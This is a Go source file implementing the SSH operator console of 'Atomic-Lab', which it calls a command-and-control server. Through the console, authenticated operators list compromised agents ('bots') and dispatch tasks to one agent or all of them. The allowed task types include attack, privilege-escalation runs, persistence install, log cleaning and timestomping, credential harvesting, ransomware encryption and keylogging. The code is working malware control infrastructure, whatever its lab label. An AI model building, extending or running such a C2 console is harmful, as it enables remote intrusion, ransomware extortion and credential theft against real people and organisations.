// Package admin implements the SSH administration entry for Atomic-Lab.
// Authentication is public-key only; each authorized key maps to a C2 user
// account whose role controls the available commands.
package admin

import (
	"bufio"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/hex"
	"encoding/pem"
	"errors"
	"fmt"
	"io"
	"log/slog"
	"net"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"sync/atomic"
	"time"

	"golang.org/x/crypto/ssh"

	"atomic-lab/internal/hub"
	"atomic-lab/internal/protocol"
	"atomic-lab/internal/store"
)

// Server is the SSH admin server.
type Server struct {
	Store              *store.Store
	Hub                *hub.Hub
	Logger             *slog.Logger
	ListenAddr         string
	HostKeyFile        string
	AuthorizedKeysFile string
	MaxSessions        int
	IdleTimeout        time.Duration
	MaxConns           int
	HandshakeTimeout   time.Duration
	authorized         map[string]string // marshaled public key -> username/comment
	signer             ssh.Signer
	hostKeyInitialized bool
}

// NewServer constructs an admin server.
func NewServer(st *store.Store, h *hub.Hub, logger *slog.Logger, listenAddr, hostKeyFile, authorizedKeysFile string) *Server {
	if logger == nil {
		logger = slog.Default()
	}
	return &Server{
		Store: st, Hub: h, Logger: logger, ListenAddr: listenAddr,
		HostKeyFile: hostKeyFile, AuthorizedKeysFile: authorizedKeysFile,
		MaxSessions: 16, IdleTimeout: 15 * time.Minute,
		MaxConns: 256, HandshakeTimeout: 10 * time.Second,
	}
}

// EnsureHostKey creates an Ed25519 SSH host key at path if it does not exist.
func EnsureHostKey(path string) error {
	if _, err := os.Stat(path); err == nil {
		return nil
	}
	if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
		return fmt.Errorf("admin: mkdir host key dir: %w", err)
	}
	_, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		return err
	}
	block, err := ssh.MarshalPrivateKey(priv, "atomic-lab-host")
	if err != nil {
		return fmt.Errorf("admin: marshal host key: %w", err)
	}
	data := pem.EncodeToMemory(block)
	return os.WriteFile(path, data, 0o600)
}

// LoadAuthorizedKeys reads an authorized_keys file. Only keys with a non-empty
// username comment are accepted; blank/comment-only or unannotated keys are
// ignored so clients cannot choose their own SSH username.
func LoadAuthorizedKeys(path string) (map[string]string, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, fmt.Errorf("admin: read authorized keys: %w", err)
	}
	out := make(map[string]string)
	for len(data) > 0 {
		pub, comment, _, rest, err := ssh.ParseAuthorizedKey(data)
		if err != nil {
			// Skip malformed line but be strict if nothing can be parsed.
			idx := 0
			for idx < len(data) && data[idx] != '\n' {
				idx++
			}
			if idx < len(data) {
				data = data[idx+1:]
			} else {
				data = nil
			}
			continue
		}
		data = rest
		name := strings.TrimSpace(comment)
		if name == "" {
			continue
		}
		out[string(pub.Marshal())] = name
	}
	if len(out) == 0 {
		return nil, errors.New("admin: no valid authorized keys")
	}
	return out, nil
}

// Init loads the host key and authorized keys.
func (s *Server) Init() error {
	if s.Store == nil || s.Hub == nil {
		return errors.New("admin: store and hub required")
	}
	if err := EnsureHostKey(s.HostKeyFile); err != nil {
		return err
	}
	keyBytes, err := os.ReadFile(s.HostKeyFile)
	if err != nil {
		return fmt.Errorf("admin: read host key: %w", err)
	}
	signer, err := ssh.ParsePrivateKey(keyBytes)
	if err != nil {
		return fmt.Errorf("admin: parse host key: %w", err)
	}
	s.signer = signer
	keys, err := LoadAuthorizedKeys(s.AuthorizedKeysFile)
	if err != nil {
		return err
	}
	s.authorized = keys
	if s.MaxSessions <= 0 {
		s.MaxSessions = 16
	}
	if s.IdleTimeout <= 0 {
		s.IdleTimeout = 15 * time.Minute
	}
	return nil
}

// Serve accepts SSH connections on ln until ctx is cancelled.
func (s *Server) Serve(ctx context.Context, ln net.Listener) error {
	if s.signer == nil || s.authorized == nil {
		if err := s.Init(); err != nil {
			return err
		}
	}
	cfg := &ssh.ServerConfig{
		MaxAuthTries:  3,
		ServerVersion: "SSH-2.0-AtomicLab",
	}
	cfg.AddHostKey(s.signer)
	cfg.PublicKeyCallback = func(c ssh.ConnMetadata, pub ssh.PublicKey) (*ssh.Permissions, error) {
		name, ok := s.authorized[string(pub.Marshal())]
		if !ok {
			return nil, errors.New("unknown public key")
		}
		if name == "" || name == pub.Type() {
			return nil, errors.New("authorized key must include a username comment")
		}
		ctx2, cancel := context.WithTimeout(context.Background(), 3*time.Second)
		defer cancel()
		u, err := s.Store.GetUserByUsername(ctx2, name)
		if err != nil || u.Disabled {
			return nil, errors.New("account not found or disabled")
		}
		return &ssh.Permissions{Extensions: map[string]string{"username": u.Username, "role": u.Role}}, nil
	}
	go func() {
		<-ctx.Done()
		_ = ln.Close()
	}()
	maxConns := s.MaxConns
	if maxConns <= 0 {
		maxConns = 256
	}
	sem := make(chan struct{}, maxConns)
	for {
		conn, err := ln.Accept()
		if err != nil {
			if ctx.Err() != nil {
				return nil
			}
			return fmt.Errorf("admin: accept: %w", err)
		}
		select {
		case sem <- struct{}{}:
			go func(c net.Conn) {
				defer func() { <-sem }()
				s.handleConn(ctx, cfg, c)
			}(conn)
		default:
			s.Logger.Warn("admin: connection limit reached, rejecting", "limit", maxConns)
			_ = conn.Close()
		}
	}
}

// ListenAndServe listens on ListenAddr and serves.
func (s *Server) ListenAndServe(ctx context.Context) error {
	ln, err := net.Listen("tcp", s.ListenAddr)
	if err != nil {
		return fmt.Errorf("admin: listen %s: %w", s.ListenAddr, err)
	}
	return s.Serve(ctx, ln)
}

func (s *Server) handleConn(ctx context.Context, cfg *ssh.ServerConfig, raw net.Conn) {
	defer raw.Close()
	hsTimeout := s.HandshakeTimeout
	if hsTimeout <= 0 {
		hsTimeout = 10 * time.Second
	}
	_ = raw.SetDeadline(time.Now().Add(hsTimeout))
	conn, chans, reqs, err := ssh.NewServerConn(raw, cfg)
	if err != nil {
		s.Logger.Debug("admin: ssh handshake failed", "remote", raw.RemoteAddr().String(), "err", err)
		return
	}
	defer conn.Close()
	_ = raw.SetDeadline(time.Time{})
	username := conn.Permissions.Extensions["username"]
	role := conn.Permissions.Extensions["role"]
	logger := s.Logger.With("remote", raw.RemoteAddr().String(), "user", username, "role", role)
	go ssh.DiscardRequests(reqs)
	var active atomic.Int32
	for newChan := range chans {
		if newChan.ChannelType() != "session" {
			_ = newChan.Reject(ssh.UnknownChannelType, "only session channels supported")
			continue
		}
		if int(active.Add(1)) > s.MaxSessions {
			active.Add(-1)
			_ = newChan.Reject(ssh.ResourceShortage, "too many sessions")
			continue
		}
		ch, requests, err := newChan.Accept()
		if err != nil {
			active.Add(-1)
			continue
		}
		go func(ch ssh.Channel, requests <-chan *ssh.Request) {
			defer func() { _ = ch.Close(); active.Add(-1) }()
			s.handleSession(ctx, ch, requests, username, role, logger)
		}(ch, requests)
	}
}

type actor struct {
	Username string
	Role     string
	Remote   string
}

func (a actor) canWrite() bool { return a.Role == "admin" || a.Role == "operator" }
func (a actor) isAdmin() bool  { return a.Role == "admin" }

func (s *Server) audit(a actor, action, target, result, detail string) {
	_ = s.Store.AppendAudit(context.Background(), store.AuditEntry{
		Actor: a.Username, ActorType: "admin", Action: action, Target: target, Result: result, SourceIP: a.Remote, Detail: detail,
	})
}

// refreshActor revalidates the SSH session's user on every command so role
// changes, disablement or deletion take effect without waiting for disconnect.
func (s *Server) refreshActor(ctx context.Context, ac actor) (actor, error) {
	if ac.Username == "" || s.Store == nil {
		return ac, nil
	}
	u, err := s.Store.GetUserByUsername(ctx, ac.Username)
	if err != nil {
		return ac, errors.New("admin: session user no longer exists")
	}
	if u.Disabled {
		return ac, errors.New("admin: session user is disabled")
	}
	ac.Role = u.Role
	return ac, nil
}

func (s *Server) handleSession(ctx context.Context, ch ssh.Channel, requests <-chan *ssh.Request, username, role string, logger *slog.Logger) {
	ac := actor{Username: username, Role: role}
	for req := range requests {
		switch req.Type {
		case "shell":
			if req.WantReply {
				_ = req.Reply(true, nil)
			}
			s.runShell(ctx, ch, ac, logger)
			return
		case "exec":
			var payload struct{ Command string }
			if err := ssh.Unmarshal(req.Payload, &payload); err != nil {
				if req.WantReply {
					_ = req.Reply(false, nil)
				}
				return
			}
			if req.WantReply {
				_ = req.Reply(true, nil)
			}
			code := s.RunCommand(ctx, ac, payload.Command, ch)
			_, _ = ch.SendRequest("exit-status", false, ssh.Marshal(struct{ Status uint32 }{uint32(code)}))
			return
		case "env", "pty-req", "window-change":
			// Accepted for compatibility with OpenSSH clients; no PTY allocation.
			if req.WantReply {
				_ = req.Reply(true, nil)
			}
		default:
			if req.WantReply {
				_ = req.Reply(false, nil)
			}
		}
	}
}

func (s *Server) runShell(ctx context.Context, ch ssh.Channel, ac actor, logger *slog.Logger) {
	_, _ = io.WriteString(ch, "Atomic-Lab admin SSH\r\nType 'help' for commands, 'exit' to disconnect.\r\n")
	reader := bufio.NewReaderSize(ch, 8192)
	idle := s.IdleTimeout
	if idle <= 0 {
		idle = 15 * time.Minute
	}
	activity := make(chan struct{}, 1)
	stopPump := make(chan struct{})
	defer close(stopPump)
	go func() {
		timer := time.NewTimer(idle)
		defer timer.Stop()
		for {
			select {
			case <-timer.C:
				// Closing the channel unblocks ReadString in the shell loop and
				// enforces the configured idle timeout for authenticated shells.
				_ = ch.Close()
				return
			case <-activity:
				if !timer.Stop() {
					select {
					case <-timer.C:
					default:
					}
				}
				timer.Reset(idle)
			case <-stopPump:
				return
			}
		}
	}()
	for {
		select {
		case activity <- struct{}{}:
		default:
		}
		_, _ = io.WriteString(ch, fmt.Sprintf("atomic@%s> ", ac.Username))
		line, err := readLimitedLine(reader, 64<<10)
		if err != nil {
			return
		}
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		if line == "exit" || line == "quit" || line == "logout" {
			_, _ = io.WriteString(ch, "bye\r\n")
			return
		}
		code := s.RunCommand(ctx, ac, line, ch)
		_ = code
		_, _ = io.WriteString(ch, "\r\n")
	}
}

func readLimitedLine(r *bufio.Reader, max int) (string, error) {
	var buf []byte
	for {
		frag, err := r.ReadSlice('\n')
		if len(buf)+len(frag) > max {
			for errors.Is(err, bufio.ErrBufferFull) {
				_, err = r.ReadSlice('\n')
			}
			return "", errors.New("admin: command line exceeds 64 KiB limit")
		}
		buf = append(buf, frag...)
		if errors.Is(err, bufio.ErrBufferFull) {
			continue
		}
		if err != nil {
			return string(buf), err
		}
		return string(buf), nil
	}
}

func newTaskID() string {
	b := make([]byte, 16)
	if _, err := rand.Read(b); err != nil {
		return "task-" + time.Now().Format("20060102150405.000000")
	}
	return hex.EncodeToString(b)
}

// RunCommand executes one admin command and writes its output to w.
func (s *Server) RunCommand(ctx context.Context, ac actor, line string, w io.Writer) int {
	fields := strings.Fields(strings.TrimSpace(line))
	if len(fields) == 0 {
		return 0
	}
	if refreshed, err := s.refreshActor(ctx, ac); err != nil {
		fmt.Fprintln(w, err.Error())
		return 1
	} else {
		ac = refreshed
	}
	cmd := strings.ToLower(fields[0])
	args := fields[1:]
	switch cmd {
	case "help", "?":
		fmt.Fprintln(w, "Commands: help status agents agent <id> tasks [limit] task <id> create <type> <selector|-> [payload-json] cancel <task-id> users user <list|create|reset-password|disable|enable|role|remove> token <create|list|revoke> audit [limit] exit")
		return 0
	case "status":
		online := s.Hub.Count()
		tasks, _ := s.Store.ListTasks(ctx, 500)
		counts := map[string]int{}
		for _, t := range tasks {
			counts[t.State]++
		}
		fmt.Fprintf(w, "online_agents=%d tasks_total=%d pending=%d assigned=%d succeeded=%d failed=%d\r\n", online, len(tasks), counts["pending"], counts["assigned"], counts["succeeded"], counts["failed"])
		return 0
	case "agents", "bots":
		agents, err := s.Store.ListAgents(ctx, 500)
		if err != nil {
			fmt.Fprintln(w, "error: cannot list agents")
			return 1
		}
		sort.Slice(agents, func(i, j int) bool { return agents[i].AgentID < agents[j].AgentID })
		for _, a := range agents {
			online := "offline"
			if s.Hub.Get(a.AgentID) != nil {
				online = "online"
			}
			fmt.Fprintf(w, "%s state=%s arch=%s os=%s version=%s src=%s last_seen=%d\r\n", a.AgentID, online, a.Arch, a.OS, a.AgentVersion, a.SourceIP, a.LastSeen)
		}
		return 0
	case "agent":
		if len(args) != 1 {
			fmt.Fprintln(w, "usage: agent <agent-id>")
			return 2
		}
		a, err := s.Store.GetAgent(ctx, args[0])
		if err != nil {
			fmt.Fprintln(w, "agent not found")
			return 1
		}
		online := s.Hub.Get(a.AgentID) != nil
		fmt.Fprintf(w, "agent_id=%s online=%v db_state=%s arch=%s os=%s kernel=%s version=%s src=%s first_seen=%d last_seen=%d\r\n", a.AgentID, online, a.State, a.Arch, a.OS, a.Kernel, a.AgentVersion, a.SourceIP, a.FirstSeen, a.LastSeen)
		return 0
	case "tasks":
		limit := 50
		if len(args) == 1 {
			if n, err := fmt.Sscanf(args[0], "%d", &limit); err != nil || n != 1 || limit <= 0 || limit > 1000 {
				fmt.Fprintln(w, "usage: tasks [limit]")
				return 2
			}
		}
		tasks, err := s.Store.ListTasks(ctx, limit)
		if err != nil {
			fmt.Fprintln(w, "error: cannot list tasks")
			return 1
		}
		for _, t := range tasks {
			fmt.Fprintf(w, "%s type=%s state=%s priority=%d selector=%q created_by=%s attempts=%d\r\n", t.ID, t.Type, t.State, t.Priority, t.TargetSelector, t.CreatedBy, t.Attempts)
		}
		return 0
	case "task":
		if len(args) != 1 {
			fmt.Fprintln(w, "usage: task <task-id>")
			return 2
		}
		t, err := s.Store.GetTask(ctx, args[0])
		if err != nil {
			fmt.Fprintln(w, "task not found")
			return 1
		}
		fmt.Fprintf(w, "id=%s type=%s state=%s priority=%d selector=%q created_by=%s created_at=%d updated_at=%d expires_at=%d attempts=%d result=%q error=%q\r\n", t.ID, t.Type, t.State, t.Priority, t.TargetSelector, t.CreatedBy, t.CreatedAt, t.UpdatedAt, t.ExpiresAt, t.Attempts, t.Result, t.Error)
		return 0
	case "create":
		if !ac.canWrite() {
			fmt.Fprintln(w, "permission denied: operator or admin role required")
			return 1
		}
		if len(args) < 2 || len(args) > 3 {
			fmt.Fprintln(w, "usage: create <type> <selector|-> [payload-json]")
			return 2
		}
		taskType := args[0]
		switch taskType {
		case "noop", "ping", "telemetry", "attack", "local_privesc_check", "local_privesc_run", "update",
			"persist_install", "persist_uninstall", "persist_status",
			"evasion_check", "evasion_clean", "evasion_timestomp", "evasion_masquerade",
			"harvest_credentials", "ransom_encrypt", "ransom_decrypt",
			"keylog_start", "keylog_stop", "keylog_dump":
		default:
			fmt.Fprintln(w, "unknown task type")
			return 2
		}
		selector := args[1]
		if selector == "-" {
			selector = ""
		}
		payload := []byte("{}")
		if len(args) == 3 {
			payload = []byte(args[2])
		}
		id := newTaskID()
		created, err := s.Store.CreateTask(ctx, store.Task{ID: id, Type: taskType, Payload: payload, TargetSelector: selector, CreatedBy: ac.Username})
		if err != nil {
			fmt.Fprintln(w, "error: create task failed")
			return 1
		}
		state := created.State
		if selector != "" {
			assign := protocol.TaskAssign{TaskID: created.ID, Type: created.Type, Payload: created.Payload}
			if f, err := protocol.NewJSONFrame(protocol.TypeTaskAssign, 0, protocol.FlagRequestACK, assign); err == nil {
				queued := false
				if selector == "all" {
					q, _ := s.Hub.Broadcast(f)
					queued = q > 0
				} else if s.Hub.SendToAgent(selector, f) == nil {
					queued = true
				}
				if queued {
					_ = s.Store.UpdateTaskState(ctx, created.ID, "assigned", "", "")
					state = "assigned"
				}
			}
		}
		s.audit(ac, "task.create", created.ID, "ok", fmt.Sprintf("type=%s selector=%q source=ssh", taskType, selector))
		fmt.Fprintf(w, "created task id=%s type=%s state=%s selector=%q\r\n", created.ID, created.Type, state, selector)
		return 0
	case "cancel":
		if !ac.canWrite() {
			fmt.Fprintln(w, "permission denied: operator or admin role required")
			return 1
		}
		if len(args) != 1 {
			fmt.Fprintln(w, "usage: cancel <task-id>")
			return 2
		}
		t, err := s.Store.GetTask(ctx, args[0])
		if err != nil {
			fmt.Fprintln(w, "task not found")
			return 1
		}
		if t.State == "succeeded" || t.State == "failed" || t.State == "cancelled" {
			fmt.Fprintln(w, "task is already terminal")
			return 1
		}
		if err := s.Store.UpdateTaskState(ctx, t.ID, "cancelled", "", ""); err != nil {
			fmt.Fprintln(w, "error: cancel failed")
			return 1
		}
		if t.TargetSelector != "" {
			if f, err := protocol.NewJSONFrame(protocol.TypeTaskCancel, 0, 0, map[string]string{"task_id": t.ID}); err == nil {
				if t.TargetSelector == "all" {
					s.Hub.Broadcast(f)
				} else {
					_ = s.Hub.SendToAgent(t.TargetSelector, f)
				}
			}
		}
		s.audit(ac, "task.cancel", t.ID, "ok", "source=ssh")
		fmt.Fprintf(w, "cancelled task id=%s\r\n", t.ID)
		return 0
	case "users":
		if !ac.isAdmin() {
			fmt.Fprintln(w, "permission denied: admin role required")
			return 1
		}
		users, err := s.Store.ListUsers(ctx)
		if err != nil {
			fmt.Fprintln(w, "error: cannot list users")
			return 1
		}
		for _, u := range users {
			fmt.Fprintf(w, "%s role=%s disabled=%v failed=%d\r\n", u.Username, u.Role, u.Disabled, u.FailedAttempts)
		}
		return 0
	case "user":
		return s.cmdUser(ctx, ac, args, w)
	case "token":
		return s.cmdToken(ctx, ac, args, w)
	case "audit":
		if !ac.isAdmin() {
			fmt.Fprintln(w, "permission denied: admin role required")
			return 1
		}
		limit := 50
		if len(args) == 1 {
			if n, err := fmt.Sscanf(args[0], "%d", &limit); err != nil || n != 1 || limit <= 0 || limit > 1000 {
				fmt.Fprintln(w, "usage: audit [limit]")
				return 2
			}
		}
		entries, err := s.Store.ListAudit(ctx, limit)
		if err != nil {
			fmt.Fprintln(w, "error: cannot list audit")
			return 1
		}
		for _, e := range entries {
			fmt.Fprintf(w, "%d actor=%s action=%s target=%q result=%s detail=%q\r\n", e.TS, e.Actor, e.Action, e.Target, e.Result, e.Detail)
		}
		return 0
	case "exit", "quit", "logout":
		_, _ = io.WriteString(w, "use SSH disconnect to close the session\r\n")
		return 0
	default:
		fmt.Fprintf(w, "unknown command: %s (type 'help')\r\n", fields[0])
		return 2
	}
}
